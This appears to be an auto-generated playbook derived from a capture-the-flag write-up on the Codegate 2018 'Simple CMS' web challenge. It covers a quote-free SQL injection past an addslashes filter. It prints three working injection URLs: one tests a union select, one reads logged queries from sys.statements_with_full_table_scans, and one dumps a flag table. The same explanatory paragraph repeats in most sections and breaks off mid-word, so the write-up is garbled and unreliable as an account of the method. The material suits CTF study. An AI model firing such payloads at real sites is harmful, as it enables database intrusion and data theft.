# Simple CMS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-532E196FFC900BB4`
> Repository: pwning/public-writeup
> Original path: codegate2018/Simple CMS/README.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2018/Simple%20CMS/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Codegate 2018
**Difficulty:** 

## Description

We are given a URL and a zip file with PHP source code, fbbc0672fb3688a554ddb76e95c4971b.zip. The first thing we notice is *waf.php* which is responsible for filtering user input. All of the program logic is in the classes directory. The primary function of *waf.php* is to call addslashes on every input, e.g. query parameters, form data, cookies, etc. This is a decent hint that we need to look for an SQL injection bug that doesn't require us to use any quotes. Looking at DB.class.php, it appears that many parameters to fetch\_multi\_row are not enclosed in single quotes, so we start by looking at its callers. The only interesting caller is action\_search. It passes the result of get\_search\_query in as a condition which is unescaped. Unfortunately, it also encloses the column name within parentheses and action\_search filters any input that contains a parenthesis. One interesting charac

## Concept

We are given a URL and a zip file with PHP source code, fbbc0672fb3688a554ddb76e95c4971b.zip. The first thing we notice is *waf.php* which is responsible for filtering user input. All of the program logic is in the classes directory. The primary function of *waf.php* is to call addslashes on every input, e.g. query parameters, form data, cookies, etc. This is a decent hint that we need to look for an SQL injection bug that doesn't require us to use any quotes. Looking at DB.class.php, it appears that many parameters to fetch\_multi\_row are not enclosed in single quotes, so we start by looking at its callers. The only interesting caller is action\_search. It passes the result of get\_search\_query in as a condition which is unescaped. Unfortunately, it also encloses the column name within parentheses and action\_search filters any input that contains a parenthesis. One interesting charac

## Objective

Reproduce the documented solution for Simple CMS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Simple CMS - Web Challenge
- Simple CMS - Web Challenge (command 2)
- Simple CMS - Web Challenge (command 3)

## Tools

file

## Phases

### analysis: Simple CMS - Web Challenge

We are given a URL and a zip file with PHP source code, fbbc0672fb3688a554ddb76e95c4971b.zip. The first thing we notice is *waf.php* which is responsible for filtering user input. All of the program logic is in the classes directory. The primary function of *waf.php* is to call addslashes on every input, e.g. query parameters, form data, cookies, etc. This is a decent hint that we need to look for an SQL injection bug that doesn't require us to use any quotes. Looking at DB.class.php, it appears

Documented artifact:
http://{target_ip}/index.php?act=board&mid=search&col=%23&type=1&search=%0a1)=0%20union%20select%201,2,3,4,5%20%23

### analysis: Simple CMS - Web Challenge (command 2)

We are given a URL and a zip file with PHP source code, fbbc0672fb3688a554ddb76e95c4971b.zip. The first thing we notice is *waf.php* which is responsible for filtering user input. All of the program logic is in the classes directory. The primary function of *waf.php* is to call addslashes on every input, e.g. query parameters, form data, cookies, etc. This is a decent hint that we need to look for an SQL injection bug that doesn't require us to use any quotes. Looking at DB.class.php, it appears

Documented artifact:
http://{target_ip}/index.php?act=board&mid=search&col=%23&type=1&search=%0a1)=0%20union%20select%201,query,3,4,5%20from%20sys.statements_with_full_table_scans%20%23

...

SELECT * FROM `41786c497656426a6149_board` WHERE `LOWER` (?)

### analysis: Simple CMS - Web Challenge (command 3)

We are given a URL and a zip file with PHP source code, fbbc0672fb3688a554ddb76e95c4971b.zip. The first thing we notice is *waf.php* which is responsible for filtering user input. All of the program logic is in the classes directory. The primary function of *waf.php* is to call addslashes on every input, e.g. query parameters, form data, cookies, etc. This is a decent hint that we need to look for an SQL injection bug that doesn't require us to use any quotes. Looking at DB.class.php, it appears

Documented artifact:
http://{target_ip}/index.php?act=board&mid=search&col=%23&type=1&search=%0a1)=0%20union%20select%20*%20from%20(select%201)%20as%20b%20join%20(select%20*%20from%2041786c497656426a6149_flag)%20as%20a%20on%201=1%23

<REDACTED_FLAG>

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2018/Simple CMS/README.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2018/Simple%20CMS/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
